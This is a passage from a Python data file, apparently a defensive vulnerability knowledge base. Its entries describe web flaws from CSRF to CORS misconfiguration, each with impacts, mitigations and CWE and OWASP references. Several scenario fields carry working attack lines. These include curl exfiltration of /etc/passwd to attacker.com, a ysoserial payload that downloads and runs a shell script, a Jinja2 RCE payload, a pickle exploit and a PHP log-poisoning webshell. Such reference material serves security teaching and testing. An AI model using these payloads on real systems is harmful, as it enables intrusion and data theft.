            "for account takeover, initiating financial transactions, modifying security settings, creating administrative "
            "accounts, or deleting data — without the victim's knowledge or consent."
        ),
        "mitigations": [
            "Implement CSRF tokens — unpredictable, per-session values tied to the user session and validated server-side on every state-changing request.",
            "Set the SameSite=Strict or SameSite=Lax attribute on session cookies to prevent cross-site request inclusion.",
            "Validate the Origin and Referer headers for sensitive actions, rejecting requests from unexpected origins.",
            "Use the Double Submit Cookie pattern for stateless CSRF protection in APIs.",
            "Require re-authentication for high-sensitivity actions (password change, payment, account deletion).",
        ],
        "cwe_ids": ["CWE-352"],
        "owasp_refs": ["OWASP A01:2021 - Broken Access Control"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://owasp.org/www-community/attacks/csrf"],
    },

    # -------------------------------------------------------------------------
    # IDOR
    # -------------------------------------------------------------------------
    {
        "slug": "idor",
        "title": "Insecure Direct Object Reference (IDOR)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "access-control", "bola"],
        "description": (
            "Insecure Direct Object Reference (IDOR) occurs when an application uses user-controllable input to access "
            "objects (database records, files, accounts) without verifying that the requesting user is authorised to "
            "access that specific object. The attacker manipulates an identifier — typically a numeric ID, UUID, or "
            "filename — in a request to access another user's resource. IDOR is one of the most commonly found and "
            "reported vulnerabilities in bug bounty programs and is classified under Broken Access Control in OWASP."
        ),
        "impact": (
            "Depending on the object type and action, IDOR enables unauthorised read access to other users' data, "
            "modification or deletion of other users' records, horizontal privilege escalation across accounts, "
            "and vertical privilege escalation if administrative object identifiers are predictable."
        ),
        "mitigations": [
            "Implement object-level authorisation checks on every resource access — verify that the authenticated user owns or is permitted to access the requested object.",
            "Use indirect references (random UUIDs, hashed identifiers) instead of sequential integers where feasible.",
            "Apply a centralised access control layer that is consistently enforced across all routes.",
            "Conduct access control testing as part of every feature review — test with a second user account and verify cross-account access is denied.",
            "Log all access denials for monitoring and alerting on enumeration attempts.",
        ],
        "cwe_ids": ["CWE-639", "CWE-284"],
        "owasp_refs": ["OWASP A01:2021 - Broken Access Control", "OWASP API1:2023 - Broken Object Level Authorization"],
        "cve_ids": [],
        "scenario": (
            "A user views their invoice at /api/invoices/1042. By changing the ID to /api/invoices/1041, "
            "they receive another user's invoice with full name, address, and payment details — no authorisation "
            "check is performed beyond verifying the user is logged in."
        ),
        "references": ["https://portswigger.net/web-security/access-control/idor"],
    },
    {
        "slug": "idor-vertical",
        "title": "Vertical Privilege Escalation via IDOR",
        "parent_slug": "idor",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "access-control", "privilege-escalation"],
        "description": (
            "Vertical privilege escalation via IDOR occurs when an attacker accesses functionality or data reserved for "
            "higher-privileged roles by manipulating object references. Unlike horizontal IDOR (accessing peer accounts), "
            "vertical escalation allows a regular user to perform administrative operations by referencing admin-level "
            "object IDs or accessing admin API endpoints with a user-level session token. This is particularly dangerous "
            "when administrative and user APIs share the same codebase without role verification on each endpoint."
        ),
        "impact": (
            "Full administrative compromise — an attacker with a regular user account can perform any action available "
            "to administrators including user management, configuration changes, data deletion, and audit log manipulation, "
            "effectively achieving complete application takeover."
        ),
        "mitigations": [
            "Enforce role-based access control (RBAC) checks on every endpoint — verify both authentication and the required permission level.",
            "Separate administrative APIs under a different routing prefix with middleware-level role enforcement.",
            "Never rely solely on UI restrictions to prevent access to admin functionality.",
            "Implement automated testing that verifies low-privilege tokens cannot access high-privilege endpoints.",
            "Apply the principle of least privilege — do not grant users access to objects beyond their role's scope.",
        ],
        "cwe_ids": ["CWE-639", "CWE-269"],
        "owasp_refs": ["OWASP A01:2021 - Broken Access Control"],
        "cve_ids": [],
        "scenario": (
            "A regular user discovers the admin panel at /admin/users/delete/5. "
            "Their regular session cookie is accepted and the user is deleted — the endpoint only checks that the user "
            "is authenticated, not that they have admin role."
        ),
        "references": ["https://portswigger.net/web-security/access-control"],
    },

    # -------------------------------------------------------------------------
    # Path Traversal / LFI
    # -------------------------------------------------------------------------
    {
        "slug": "path-traversal",
        "title": "Path Traversal",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "file-access"],
        "description": (
            "Path traversal (directory traversal) enables an attacker to read arbitrary files on the server by manipulating "
            "file path parameters with ../ sequences. When an application constructs a file path using user input without "
            "proper validation, the attacker can traverse outside the intended directory to access sensitive system files, "
            "configuration files, or application source code. The vulnerability exists wherever user input influences "
            "file system operations — file download, image loading, template rendering, and log viewing."
        ),
        "impact": (
            "Attackers can read /etc/passwd, /etc/shadow, private SSH keys, application configuration files containing "
            "database credentials and API secrets, web server configuration files, and application source code. In "
            "write-capable contexts, path traversal can enable overwriting critical files or uploading webshells."
        ),
        "mitigations": [
            "Validate and canonicalise file paths — resolve the path to its canonical form and verify it starts with the expected base directory.",
            "Use an allowlist of permitted files or directories rather than blocking traversal sequences.",
            "Avoid passing user-controlled values to file system operations — use indirect references (IDs) that map to file paths internally.",
            "Run the application with minimal file system permissions — restrict read access to only required directories.",
            "Reject inputs containing ../, ..\\ , or URL-encoded equivalents (%2e%2e%2f).",
        ],
        "cwe_ids": ["CWE-22"],
        "owasp_refs": ["OWASP A01:2021 - Broken Access Control"],
        "cve_ids": ["CVE-2021-41773"],
        "scenario": (
            "A file download endpoint: /download?file=report.pdf. "
            "An attacker requests: /download?file=../../../../etc/passwd "
            "and receives the system password file because the path is constructed as: BASE_DIR + user_input "
            "without canonicalisation."
        ),
        "references": ["https://portswigger.net/web-security/file-path-traversal"],
    },
    {
        "slug": "lfi",
        "title": "Local File Inclusion (LFI)",
        "parent_slug": "path-traversal",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["owasp", "pentest", "bugbounty", "file-inclusion", "rce"],
        "description": (
            "Local File Inclusion (LFI) occurs when a PHP or similar server-side application includes files based on "
            "user-supplied input without adequate validation. Unlike path traversal which reads file contents, LFI "
            "executes the included file as server-side code if it contains valid PHP. This enables attackers to include "
            "log files they have previously polluted with PHP code (log poisoning), /proc/self/environ, or session files "
            "to achieve remote code execution. LFI without code execution still enables sensitive file disclosure."
        ),
        "impact": (
            "LFI with log poisoning or session file inclusion can escalate to remote code execution, allowing full "
            "server compromise. Without code execution, LFI still enables reading of configuration files, source code, "
            "and credentials, which can lead to further exploitation of the infrastructure."
        ),
        "mitigations": [
            "Never use user input to determine which file to include — use a hardcoded mapping or allowlist.",
            "Disable allow_url_include and allow_url_fopen in PHP configuration to prevent remote inclusion.",
            "Validate file paths against a strict allowlist of permitted values.",
            "Restrict web server process permissions to only the application's required directories.",
            "Use open_basedir in PHP to restrict file access to a specific directory tree.",
        ],
        "cwe_ids": ["CWE-98", "CWE-22"],
        "owasp_refs": ["OWASP A01:2021 - Broken Access Control"],
        "cve_ids": [],
        "scenario": (
            "A PHP app uses: include($_GET['page'] . '.php'). An attacker poisons the access log by sending a request "
            "with User-Agent: <?php system($_GET['cmd']); ?>, then requests: ?page=../../../../var/log/apache2/access_log&cmd=id "
            "— the log file is included and the PHP payload executes."
        ),
        "references": ["https://owasp.org/www-project-web-security-testing-guide/"],
    },

    # -------------------------------------------------------------------------
    # Command Injection
    # -------------------------------------------------------------------------
    {
        "slug": "command-injection",
        "title": "OS Command Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api", "network"],
        "tags": ["owasp", "pentest", "bugbounty", "rce", "injection"],
        "description": (
            "OS Command Injection occurs when an application passes user-supplied data to a system shell command without "
            "adequate sanitisation. The attacker appends shell metacharacters (;, |, &&, $(), backtick) to terminate the "
            "intended command and inject arbitrary OS commands. This vulnerability is most commonly found in features that "
            "invoke system utilities — ping, nslookup, convert, ffmpeg, and similar tools often called via shell=True "
            "or Runtime.exec() with unsanitised input."
        ),
        "impact": (
            "Command injection results in full remote code execution on the server with the privileges of the web server "
            "process. An attacker can read and exfiltrate any file, install persistent backdoors, pivot to internal "
            "network resources, and in cloud environments steal instance credentials. It is the most critical class of "
            "web vulnerability."
        ),
        "mitigations": [
            "Never pass user input to shell commands — use language-native libraries instead (e.g., use Python's socket library instead of calling ping).",
            "If shell execution is unavoidable, use parameterised command execution (subprocess with a list argument, not shell=True).",
            "Apply strict allowlist validation on any input used in system commands — reject anything not matching the expected pattern.",
            "Run the application process with minimal OS privileges (non-root, no unnecessary capabilities).",
            "Implement egress filtering to detect and alert on unexpected outbound connections from the application server.",
        ],
        "cwe_ids": ["CWE-78"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A network diagnostic feature: /ping?host=8.8.8.8 executes: os.system('ping -c 1 ' + host). "
            "An attacker submits: host=8.8.8.8; cat /etc/passwd | curl -d @- https://attacker.com "
            "— the server pings 8.8.8.8 and then exfiltrates /etc/passwd."
        ),
        "references": ["https://portswigger.net/web-security/os-command-injection"],
    },
    {
        "slug": "command-injection-blind",
        "title": "Blind OS Command Injection",
        "parent_slug": "command-injection",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "rce", "blind", "oob"],
        "description": (
            "Blind OS command injection occurs when the application executes injected commands but does not return "
            "the command output in the HTTP response. The attacker uses time-based techniques (sleep, ping -c 10) to "
            "confirm injection, then uses out-of-band channels (DNS lookups, HTTP callbacks via curl/wget) to exfiltrate "
            "command output. Detection requires observing response time delays or monitoring out-of-band interactions "
            "via tools like Burp Collaborator."
        ),
        "impact": (
            "Functionally equivalent to non-blind command injection — full RCE is achievable through OOB exfiltration. "
            "The blind nature only increases the effort for the attacker and reduces immediate detectability, "
            "not the ultimate impact."
        ),
        "mitigations": [
            "Apply the same fixes as non-blind command injection — avoid shell execution with user input entirely.",
            "Use OOB detection tooling (Burp Collaborator, interactsh) during security testing to discover blind injection points.",
            "Monitor DNS query logs from application servers for queries to unexpected external domains.",
            "Set strict query timeout limits on all system calls to limit time-delay detection.",
            "Implement runtime application self-protection (RASP) to detect and block shell execution attempts.",
        ],
        "cwe_ids": ["CWE-78"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A feedback form sends an email and is vulnerable. The attacker injects: "
            "test@example.com; nslookup $(whoami).attacker-collaborator.com "
            "— no output is returned, but a DNS lookup of 'www.attacker-collaborator.com' confirms RCE via OOB."
        ),
        "references": ["https://portswigger.net/web-security/os-command-injection"],
    },

    # -------------------------------------------------------------------------
    # SSTI
    # -------------------------------------------------------------------------
    {
        "slug": "ssti",
        "title": "Server-Side Template Injection (SSTI)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "rce", "injection"],
        "description": (
            "Server-Side Template Injection (SSTI) occurs when user input is embedded directly into a template string "
            "that is subsequently rendered by a template engine (Jinja2, Twig, FreeMarker, Pebble, Velocity, ERB). "
            "The template engine evaluates the injected expression, allowing an attacker to execute arbitrary template "
            "directives and, through template engine APIs, access the underlying language runtime to achieve remote "
            "code execution. SSTI is commonly found in applications that generate dynamic content, email bodies, "
            "or error messages using template engines."
        ),
        "impact": (
            "SSTI frequently leads to remote code execution through template engine object introspection, enabling "
            "full server compromise. Even without direct RCE, SSTI enables reading of server-side environment variables, "
            "configuration secrets, and application source code through the template context."
        ),
        "mitigations": [
            "Never pass user input directly into template strings — render templates with user data as context variables, not as part of the template itself.",
            "Use sandboxed template environments that restrict access to dangerous classes and methods.",
            "Apply strict input validation and reject template syntax characters ({{, }}, {%, %}) from user input.",
            "Keep template engines updated as sandbox escapes are periodically discovered.",
            "Conduct SSTI testing during code review wherever user input flows into template rendering.",
        ],
        "cwe_ids": ["CWE-94"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/server-side-template-injection"],
    },
    {
        "slug": "ssti-jinja2",
        "title": "SSTI — Jinja2 (Python)",
        "parent_slug": "ssti",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "rce", "python", "jinja2"],
        "description": (
            "Jinja2 SSTI occurs in Python web applications (Flask, Django with Jinja2) that render user input as part "
            "of a template string. The attacker injects Jinja2 expressions using {{ }} delimiters and exploits Python's "
            "object model to traverse the MRO (Method Resolution Order) to access built-in classes, ultimately reaching "
            "os.popen() or subprocess. The classic payload traverses from a string's class through __mro__ to object, "
            "then iterates __subclasses__ to find a class with file read or subprocess capabilities."
        ),
        "impact": (
            "Full remote code execution on the Python application server. The attacker can execute arbitrary Python code, "
            "read files, spawn reverse shells, and exfiltrate environment variables including cloud credentials and "
            "application secrets."
        ),
        "mitigations": [
            "Use render_template() with user data as context variables — never render_template_string() with user input.",
            "Enable Jinja2's SandboxedEnvironment to restrict access to dangerous attributes.",
            "Validate that user input does not contain {{ or {% before processing.",
            "Apply WAF rules to detect Jinja2 template injection probes ({{7*7}}, {{config}}).",
            "Run the Flask application process with minimal system privileges.",
        ],
        "cwe_ids": ["CWE-94"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": ["CVE-2019-8341"],
        "scenario": (
            "A Flask error page: return render_template_string('Error: ' + user_message). "
            "An attacker submits: {{config.items()}} to leak config, then: "
            "{{''.__class__.__mro__[1].__subclasses__()[X]('id',shell=True,stdout=-1).communicate()}} to achieve RCE."
        ),
        "references": ["https://portswigger.net/research/server-side-template-injection"],
    },

    # -------------------------------------------------------------------------
    # Insecure Deserialization
    # -------------------------------------------------------------------------
    {
        "slug": "insecure-deserialization",
        "title": "Insecure Deserialization",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "rce", "deserialization", "advanced"],
        "description": (
            "Insecure deserialization occurs when an application deserialises data from an untrusted source without "
            "adequate integrity verification or type checking. Serialisation formats such as Java's native serialisation, "
            "PHP's serialize(), Python's pickle, .NET's BinaryFormatter, and YAML carry class and method information "
            "that is executed during deserialisation. An attacker can craft a malicious serialised object — a 'gadget chain' "
            "— that triggers arbitrary code execution when the application deserialises it. This is one of the most "
            "technically complex and impactful web vulnerabilities."
        ),
        "impact": (
            "Insecure deserialization commonly leads to remote code execution through gadget chains in the application's "
            "classpath. Additional impacts include authentication bypass (modifying serialised session objects), "
            "privilege escalation, and denial of service through deserialisation of deeply nested objects that exhaust "
            "heap memory."
        ),
        "mitigations": [
            "Avoid deserialising data from untrusted sources — prefer data formats without executable semantics (JSON, XML without DTDs).",
            "If deserialisation is required, sign serialised objects with HMAC and verify integrity before deserialisation.",
            "Implement a deserialisaton allowlist (ObjectInputFilter in Java) that restricts which classes can be deserialised.",
            "Use safer serialisation libraries — avoid Java ObjectInputStream, Python pickle, and .NET BinaryFormatter for untrusted data.",
            "Monitor for deserialisaton exceptions and abnormal process spawning as indicators of gadget chain exploitation.",
        ],
        "cwe_ids": ["CWE-502"],
        "owasp_refs": ["OWASP A08:2021 - Software and Data Integrity Failures"],
        "cve_ids": ["CVE-2015-4852", "CVE-2016-4437"],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/deserialization"],
    },
    {
        "slug": "deserialization-java",
        "title": "Java Deserialization (Gadget Chains)",
        "parent_slug": "insecure-deserialization",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web"],
        "tags": ["pentest", "rce", "java", "gadget-chain", "advanced"],
        "description": (
            "Java deserialization attacks exploit the native Java serialisation mechanism (ObjectInputStream.readObject()) "
            "by crafting malicious serialised objects using gadget chains — sequences of existing classes in the "
            "application's classpath that, when chained together during deserialisation, invoke arbitrary methods. "
            "Common gadget libraries include Apache Commons Collections, Spring Framework, and Groovy. Tools such as "
            "ysoserial automate gadget chain generation for known vulnerable classpaths. The vulnerability commonly "
            "affects Java EE applications, JBoss, WebLogic, and Jenkins."
        ),
        "impact": (
            "Full remote code execution on the JVM host. High-profile exploits include CVE-2015-4852 (JBoss), "
            "CVE-2015-7450 (WebSphere), and CVE-2016-9299 (Jenkins), all enabling unauthenticated RCE via "
            "deserialisation of crafted objects sent to exposed endpoints."
        ),
        "mitigations": [
            "Apply look-ahead deserialisaton filtering (Java 9+ ObjectInputFilter) to allowlist only expected classes.",
            "Use the SerialKiller library as a drop-in ObjectInputStream replacement with class filtering.",
            "Remove vulnerable gadget libraries (Commons Collections 3.x) from the classpath where not needed.",
            "Keep Java runtime and all libraries updated — many gadget chains are patched in newer versions.",
            "Deploy deserialisaton filters at the JVM agent level (NotSoSerial, contrast-rO0) for legacy applications.",
        ],
        "cwe_ids": ["CWE-502"],
        "owasp_refs": ["OWASP A08:2021 - Software and Data Integrity Failures"],
        "cve_ids": ["CVE-2015-4852", "CVE-2015-7450", "CVE-2016-9299"],
        "scenario": (
            "A Java application accepts a serialised session object as a base64-encoded cookie. "
            "An attacker generates a Commons Collections gadget chain payload using ysoserial: "
            "java -jar ysoserial.jar CommonsCollections6 'curl attacker.com/shell.sh | bash' "
            "and submits it as the session cookie — triggering RCE on deserialisation."
        ),
        "references": ["https://github.com/frohoff/ysoserial"],
    },
    {
        "slug": "deserialization-python-pickle",
        "title": "Python Pickle Deserialization RCE",
        "parent_slug": "insecure-deserialization",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "rce", "python", "pickle"],
        "description": (
            "Python's pickle module deserialises arbitrary Python objects and executes the __reduce__ method during "
            "unpickling, which can be overridden to execute arbitrary OS commands. Unlike Java gadget chains that require "
            "specific classpath conditions, pickle deserialization RCE requires no gadget chain — any crafted pickle "
            "payload can execute arbitrary code. This vulnerability is commonly found in ML model loading (joblib, pickle), "
            "caching systems (Redis with pickled values), and session stores."
        ),
        "impact": (
            "Immediate arbitrary code execution with the privileges of the Python process. Frequently exploited in "
            "ML platforms that load user-uploaded model files, Redis-backed session stores using pickle serialisation, "
            "and API endpoints that accept pickled data. Full server compromise is achievable with a one-liner payload."
        ),
        "mitigations": [
            "Never deserialise pickle data from untrusted sources — use JSON for data exchange.",
            "For ML models, use safe serialisation formats (ONNX, SafeTensors) instead of pickle.",
            "If pickle must be used, cryptographically sign payloads with HMAC and verify before unpickling.",
            "Isolate pickle deserialisation in sandboxed subprocesses with restricted capabilities.",
            "Scan uploaded files for pickle magic bytes (\\x80\\x04\\x95) to detect malicious submissions.",
        ],
        "cwe_ids": ["CWE-502"],
        "owasp_refs": ["OWASP A08:2021 - Software and Data Integrity Failures"],
        "cve_ids": [],
        "scenario": (
            "A Flask app stores session data as a pickled, base64-encoded cookie. "
            "An attacker crafts: import pickle, os; class Exploit(object): def __reduce__(self): return (os.system, ('id',)) "
            "and base64-encodes the pickled payload as the session cookie — RCE fires on the next request."
        ),
        "references": ["https://davidhamann.de/2020/04/05/exploiting-python-pickle/"],
    },

    # -------------------------------------------------------------------------
    # Prototype Pollution
    # -------------------------------------------------------------------------
    {
        "slug": "prototype-pollution",
        "title": "Prototype Pollution",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "javascript", "advanced", "rce"],
        "description": (
            "Prototype Pollution is a JavaScript vulnerability where an attacker can modify the prototype of a base "
            "object (Object.prototype), injecting properties that propagate to all objects in the application. The "
            "vulnerability arises in operations that recursively merge, clone, or assign properties from user-controlled "
            "input without sanitising keys like __proto__, constructor, or prototype. Because all JavaScript objects "
            "inherit from Object.prototype, polluted properties are accessible across the entire application context."
        ),
        "impact": (
            "Prototype pollution can lead to denial of service by breaking application logic that relies on property "
            "checks, privilege escalation by injecting properties that control authorisation logic (e.g., isAdmin: true), "
            "and remote code execution on Node.js servers through gadget chains in popular frameworks and template "
            "engines (Handlebars, EJS, Lodash)."
        ),
        "mitigations": [
            "Sanitise merge/clone inputs by rejecting keys equal to __proto__, constructor, and prototype.",
            "Use Object.create(null) to create objects without prototype inheritance for untrusted data containers.",
            "Freeze Object.prototype with Object.freeze(Object.prototype) at application startup.",
            "Use updated versions of lodash (4.17.21+), jQuery, and other libraries where prototype pollution is patched.",
            "Apply JSON Schema validation to reject unexpected key names in user-supplied objects.",
        ],
        "cwe_ids": ["CWE-1321"],
        "owasp_refs": ["OWASP A08:2021 - Software and Data Integrity Failures"],
        "cve_ids": ["CVE-2019-10744", "CVE-2019-11358"],
        "scenario": (
            "A Node.js app uses lodash merge to update user settings: _.merge({}, userInput). "
            "An attacker submits: {\"__proto__\": {\"isAdmin\": true}}. "
            "All subsequent {} checks for isAdmin return true, granting admin access to all users."
        ),
        "references": ["https://portswigger.net/daily-swig/prototype-pollution"],
    },
    {
        "slug": "prototype-pollution-server",
        "title": "Server-Side Prototype Pollution (Node.js RCE)",
        "parent_slug": "prototype-pollution",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "rce", "nodejs", "advanced"],
        "description": (
            "Server-side prototype pollution in Node.js can escalate beyond property injection to remote code execution "
            "through gadget chains in libraries such as child_process, Handlebars, EJS, and node-serialize. By polluting "
            "Object.prototype with specific properties expected by these libraries (e.g., shell, env, main), an attacker "
            "can trigger code execution paths in the application's existing dependencies without injecting new code. "
            "This class of attack is especially dangerous because it is difficult to detect and can affect seemingly "
            "unrelated application functionality."
        ),
        "impact": (
            "Full remote code execution on the Node.js server through prototype pollution gadget chains, enabling "
            "complete server compromise, credential exfiltration, and persistent backdoor installation. High-profile "
            "CVEs in Express.js ecosystem packages have demonstrated this attack in production environments."
        ),
        "mitigations": [
            "Apply the same prototype pollution mitigations — sanitise merge inputs and freeze Object.prototype.",
            "Audit all npm dependencies for known prototype pollution gadget chains using tools like PP-Finder.",
            "Keep all npm packages updated to versions where PP gadget chains are patched.",
            "Use --disable-proto=delete Node.js flag to completely disable __proto__ property access.",
            "Apply a WAF/RASP rule that detects __proto__ in JSON request bodies.",
        ],
        "cwe_ids": ["CWE-1321"],
        "owasp_refs": ["OWASP A08:2021 - Software and Data Integrity Failures"],
        "cve_ids": ["CVE-2022-37601"],
        "scenario": None,
        "references": ["https://portswigger.net/research/server-side-prototype-pollution"],
    },

    # -------------------------------------------------------------------------
    # HTTP Request Smuggling
    # -------------------------------------------------------------------------
    {
        "slug": "http-request-smuggling",
        "title": "HTTP Request Smuggling",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "advanced", "http"],
        "description": (
            "HTTP Request Smuggling exploits discrepancies in how front-end (load balancer, CDN, reverse proxy) and "
            "back-end servers interpret HTTP/1.1 request boundaries, specifically the Content-Length and Transfer-Encoding "
            "headers. By crafting a request that the two components interpret differently, an attacker can 'smuggle' a "
            "partial request prefix that is prepended to the next legitimate user's request as seen by the back-end. "
            "This allows the attacker to poison the back-end request queue, hijack other users' requests, and bypass "
            "security controls."
        ),
        "impact": (
            "Successful smuggling enables bypassing front-end security controls (WAF, authentication), capturing other "
            "users' complete HTTP requests including session tokens and credentials, XSS through reflected smuggled "
            "responses, and cache poisoning. In some configurations, request smuggling can escalate to SSRF or RCE "
            "against back-end services."
        ),
        "mitigations": [
            "Use HTTP/2 end-to-end between front-end and back-end components — HTTP/2 does not use Content-Length vs Transfer-Encoding ambiguity.",
            "Configure the front-end server to normalise ambiguous requests before forwarding (reject or resolve conflicting headers).",
            "Disable back-end connection reuse (keepalives) on the front-end to prevent request queue sharing.",
            "Test all reverse proxy configurations with Burp Suite's HTTP Request Smuggler extension.",
            "Keep reverse proxy and load balancer software (HAProxy, nginx, Varnish) updated to patched versions.",
        ],
        "cwe_ids": ["CWE-444"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": ["CVE-2019-18277"],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/request-smuggling"],
    },

    # -------------------------------------------------------------------------
    # Open Redirect
    # -------------------------------------------------------------------------
    {
        "slug": "open-redirect",
        "title": "Open Redirect",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "redirect", "phishing"],
        "description": (
            "Open redirect vulnerabilities allow attackers to craft URLs on a trusted domain that redirect users to "
            "arbitrary external URLs. When an application uses user-controlled parameters to construct redirect targets "
            "without validation, the attacker can create phishing links that appear to originate from a trusted site "
            "(e.g., https://trusted-bank.com/login?next=https://evil.com/phish). OAuth flows and post-login redirects "
            "are common sources of this vulnerability."
        ),
        "impact": (
            "Open redirects are primarily used as a phishing vector, lending legitimacy to malicious links by using "
            "a trusted domain. They can also serve as a stepping stone in OAuth token theft, bypassing state validation "
            "in some OAuth implementations, and can be chained with SSRF in certain configurations."
        ),
        "mitigations": [
            "Validate redirect targets against an explicit allowlist of permitted internal paths or trusted domains.",
            "Use relative paths for redirects rather than accepting full URLs in parameters.",
            "Reject redirect parameters containing :// or @  to block protocol-relative and credential-embedded URLs.",
            "Display an interstitial warning page when redirecting to external domains.",
            "In OAuth flows, register exact redirect URIs and reject any URI not matching the registered list.",
        ],
        "cwe_ids": ["CWE-601"],
        "owasp_refs": ["OWASP A01:2021 - Broken Access Control"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html"],
    },

    # -------------------------------------------------------------------------
    # Clickjacking
    # -------------------------------------------------------------------------
    {
        "slug": "clickjacking",
        "title": "Clickjacking",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web"],
        "tags": ["owasp", "pentest", "bugbounty", "ui-redressing"],
        "description": (
            "Clickjacking (UI Redressing) is an attack where a malicious page embeds a target application in a "
            "transparent or opaque iframe, overlaying its own deceptive UI. The victim believes they are clicking "
            "on visible elements of the attacker's page, but is actually clicking on invisible interface elements "
            "of the framed application. This can trigger any click-based action on the target application — "
            "form submissions, button clicks, payment confirmations — without the victim's knowledge."
        ),
        "impact": (
            "Clickjacking can trick users into performing sensitive actions including authorising payments, changing "
            "security settings, enabling camera/microphone permissions, following social media accounts, or confirming "
            "account deletions. Actions that normally require deliberate user intent can be triggered silently."
        ),
        "mitigations": [
            "Set the X-Frame-Options header to DENY or SAMEORIGIN to prevent the page from being embedded in iframes.",
            "Use the Content-Security-Policy frame-ancestors directive (frame-ancestors 'none' or 'self') as the modern replacement for X-Frame-Options.",
            "Implement frame-busting JavaScript (if CSP/X-Frame-Options cannot be set) as a defence-in-depth measure.",
            "Apply SameSite=Strict on session cookies to prevent cross-site embedding from carrying authenticated state.",
            "Use the sandbox attribute on iframes for any legitimate embedding to restrict functionality.",
        ],
        "cwe_ids": ["CWE-1021"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/clickjacking"],
    },

    # -------------------------------------------------------------------------
    # CORS Misconfiguration
    # -------------------------------------------------------------------------
    {
        "slug": "cors-misconfiguration",
        "title": "CORS Misconfiguration",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "cors", "access-control"],
        "description": (
            "CORS misconfiguration occurs when an application's Cross-Origin Resource Sharing policy is overly permissive, "
            "allowing untrusted origins to make credentialed cross-origin requests and read the responses. Common misconfigurations "
            "include reflecting the Origin header without validation (Access-Control-Allow-Origin: <attacker-origin>), "
            "whitelisting null origins, and using regex-based origin validation with flaws (e.g., matching evil-victim.com "
            "due to a substring match on victim.com)."
        ),
        "impact": (
            "A malicious website can make authenticated cross-origin requests to the vulnerable API and read the responses, "
            "enabling theft of sensitive data returned in API responses including PII, tokens, and business data. "
            "Combined with XSS, CORS misconfigurations enable complete API impersonation from attacker-controlled origins."
        ),
        "mitigations": [
            "Define an explicit allowlist of trusted origins and reject all others — never reflect the Origin header without validation.",
            "Do not include Access-Control-Allow-Credentials: true with Access-Control-Allow-Origin: * as browsers reject this combination for reads anyway.",
            "Avoid whitelisting null as an allowed origin — sandbox iframes and local files send a null origin.",
            "Use exact string matching for origin validation, not regex substring matching.",
            "Restrict CORS to only the endpoints that require it — don't apply permissive CORS globally.",
        ],
        "cwe_ids": ["CWE-942", "CWE-346"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": (
            "An API server reflects any Origin header: Access-Control-Allow-Origin: <whatever origin was sent>, "
            "Access-Control-Allow-Credentials: true. "
            "An attacker's page at evil.com runs: fetch('https://api.victim.com/account', {credentials:'include'}) "
            ".then(r=>r.json()).then(d=>send_to_attacker(d)) — the victim's account data is exfiltrated."
        ),
        "references": ["https://portswigger.net/web-security/cors"],
    },

    # -------------------------------------------------------------------------
    # Missing Security Headers
    # -------------------------------------------------------------------------
    {
        "slug": "missing-security-headers",
        "title": "Missing Security Headers",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Low",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "headers", "misconfiguration"],
        "description": (
            "HTTP security headers are response headers that instruct browsers to enable or restrict specific behaviours "
            "to protect users from common attacks. When these headers are absent or misconfigured, the browser applies "
            "permissive defaults that leave users vulnerable. Key missing headers include Content-Security-Policy, "
            "Strict-Transport-Security, X-Frame-Options, X-Content-Type-Options, Referrer-Policy, and "
            "Permissions-Policy. Each missing header represents a missed opportunity to reduce the attack surface."
        ),
        "impact": (
            "Missing headers individually enable specific attack classes: absent CSP increases XSS exploitability, "
            "absent HSTS enables SSL stripping, absent X-Frame-Options enables clickjacking, absent "
